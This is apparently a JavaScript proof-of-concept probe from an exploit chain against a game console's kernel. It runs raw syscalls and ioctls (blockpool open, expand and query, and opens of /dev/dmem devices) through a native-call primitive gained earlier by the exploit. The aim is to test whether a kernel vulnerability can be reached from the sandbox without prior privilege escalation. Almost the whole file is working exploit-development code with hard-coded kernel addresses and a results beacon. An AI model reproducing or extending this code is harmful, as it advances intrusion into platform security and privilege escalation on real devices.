// Finding 1 — F1-A Probe: can the sandbox EXPAND a blockpool (the last reachability gate)?
//
// Console-proven already (bp_query.js): blockpool_open(0)=fd5, a fresh pool is EMPTY
// (free1=free2=0), so mmap(fd,0x33,MAP_SHARED,2MiB) can only fail until the pool is fed
// physical Direct Memory. finding1-dmem-path.md: the blockpool expand ioctl 0xc020a801
// (fo_ioctl 0x80bbbfb0 -> mapper 0x805cc730) has NO priv_check — it is purely resource-
// gated on whether this process's DMEM container (proc+0x5c4) holds free physical memory.
// blockpool_open alone builds the full GPU-VM context (softc+0x30/0x38/0x40), so no
// graphics init is needed. xp[0] is a SIZE (not an addr); free count += xp[0]>>16.
//
// This probe fires the expand right after open, then RE-QUERIES the free counts. The
// free-count jump is the unambiguous success signal (errno is lost through the raw
// syscall wrapper, so we do not rely on it):
//   expand ret 0 AND free>=0x20  -> container was pre-populated -> F1 REACHABLE, unpriv.
//   expand ret<0 AND free still 0 -> container empty -> fall back to /dev/dmem (below).
// It also opens /dev/dmem0..2 (O_RDWR|O_NONBLOCK, like devsweep — safe) to characterize
// the fallback: if the pool is empty but /dev/dmem opens, a DMEM allocate ioctl is next;
// if /dev/dmem is denied, F1 is blocked from the sandbox without prior EoP.
//
// Non-destructive: expand only GROWS our own freshly-opened pool (reversible on close),
// a no-op on failure; the rest are read-only / open. Cannot panic.
//
// Swap over payload.js. Fallbacks: bp_query.js, dce_leak.js, payload.f12.js.

const SYS_BLOCKPOOL_OPEN = 0x28d; // 653
const SYS_OPEN = 0x5;
const SYS_IOCTL = 0x36;
const BP_EXPAND = 0xc020a801n; // _IOWR, 0x20-byte arg: add DMEM to the pool
const BP_QUERY = 0x4010a802n; // _IOR, 0x10-byte out: free/used block counts
// O_RDWR, O_NONBLOCK from core.js — do not redeclare.
const EXPAND_SIZE = 0x200000n; // 2 MiB (>>16 = 0x20 blocks)
const GPUVA_HI = 0x5000000000n; // GPU-VA window hi (per finding1-dmem-path §5 Path A)
const DMEM_DEVS = ['/dev/dmem0', '/dev/dmem1', '/dev/dmem2'];

function poc_syscall(id, args = []) {
  return { rax: id, address: native_context.targets.syscall_wrapper, args: args };
}

let st = null;

function poc_run() {
  const backing = native_context.stage.backing;

  // expand arg (0x20 bytes): size@0, gpuva_lo@8, gpuva_hi@0x10, enc@0x18
  const xp = malloc(0x20);
  for (let i = 0; i < 0x20; i += 8) write64(xp + i, 0n);
  write64(xp + 0x00, EXPAND_SIZE);
  write64(xp + 0x08, 0n);
  write64(xp + 0x10, GPUVA_HI);
  write64(xp + 0x18, 0n);

  const qbuf = malloc(0x10);
  for (let i = 0; i < 0x10; i += 8) write64(qbuf + i, 0n);

  const open = poc_syscall(SYS_BLOCKPOOL_OPEN, [0]);
  const expand = poc_syscall(SYS_IOCTL, [0, BP_EXPAND, xp]); // arg0 fd patched at runtime
  const query = poc_syscall(SYS_IOCTL, [0, BP_QUERY, qbuf]); // arg0 fd patched at runtime
  open.forward = [
    { to: expand, arg: 0 },
    { to: query, arg: 0 },
  ];

  const calls = [open, expand, query];
  const dmem_first = 3 + 1; // slot after getpid(0),open(1),expand(2),query(3)
  for (const nm of DMEM_DEVS) {
    const path = malloc(nm.length + 1);
    for (let i = 0; i < nm.length; i++) write8(path + i, nm.charCodeAt(i));
    write8(path + nm.length, 0);
    calls.push(poc_syscall(SYS_OPEN, [path, O_RDWR | O_NONBLOCK, 0]));
  }

  // slots: 0 getpid, 1 open(fd), 2 expand(ret), 3 query(ret), 4..6 dmem0..2
  st = { open: 1, expand: 2, query: 3, dmem_first, qbuf_off: qbuf - backing };
  return calls;
}

function res32(i) {
  return stage_view.getInt32(RESULT_OFF + i * 8, true);
}

function poc_main() {
  if (!st) {
    beacon('BPX', 'state missing');
    flush_beacons();
    return;
  }
  const fd = res32(st.open);
  const exp = res32(st.expand);
  const qr = res32(st.query);
  const u32 = (o) => stage_view.getUint32(st.qbuf_off + o, true) >>> 0;
  const free2 = u32(0x0);
  const free1 = u32(0x4);
  const total = free1 + free2;
  beacon('BPX', `open_fd=${fd} expand_ret=${exp} query_ret=${qr} free1=${free1} free2=${free2} total=${total}`);

  const dmem = DMEM_DEVS.map((nm, j) => `${nm}=${res32(st.dmem_first + j)}`).join(' ');
  beacon('BPX', `dmem_open: ${dmem}`);

  let verdict;
  if (exp === 0 && total >= 0x20) {
    verdict = 'EXPAND OK, pool populated -> F1 REACHABLE unprivileged; next: mmap(0x33) the fd';
  } else if (total === 0) {
    const anyDmem = DMEM_DEVS.some((_, j) => res32(st.dmem_first + j) >= 0);
    verdict = `expand failed, pool still empty -> container has no DMEM. /dev/dmem ${anyDmem ? 'OPENABLE -> need a DMEM allocate ioctl next' : 'DENIED -> F1 blocked from sandbox w/o prior EoP'}`;
  } else {
    verdict = `ambiguous: expand_ret=${exp} total=${total} (recheck xp layout / GPU-VA window)`;
  }
  beacon('BPX', `verdict: ${verdict}`);
  flush_beacons();
}
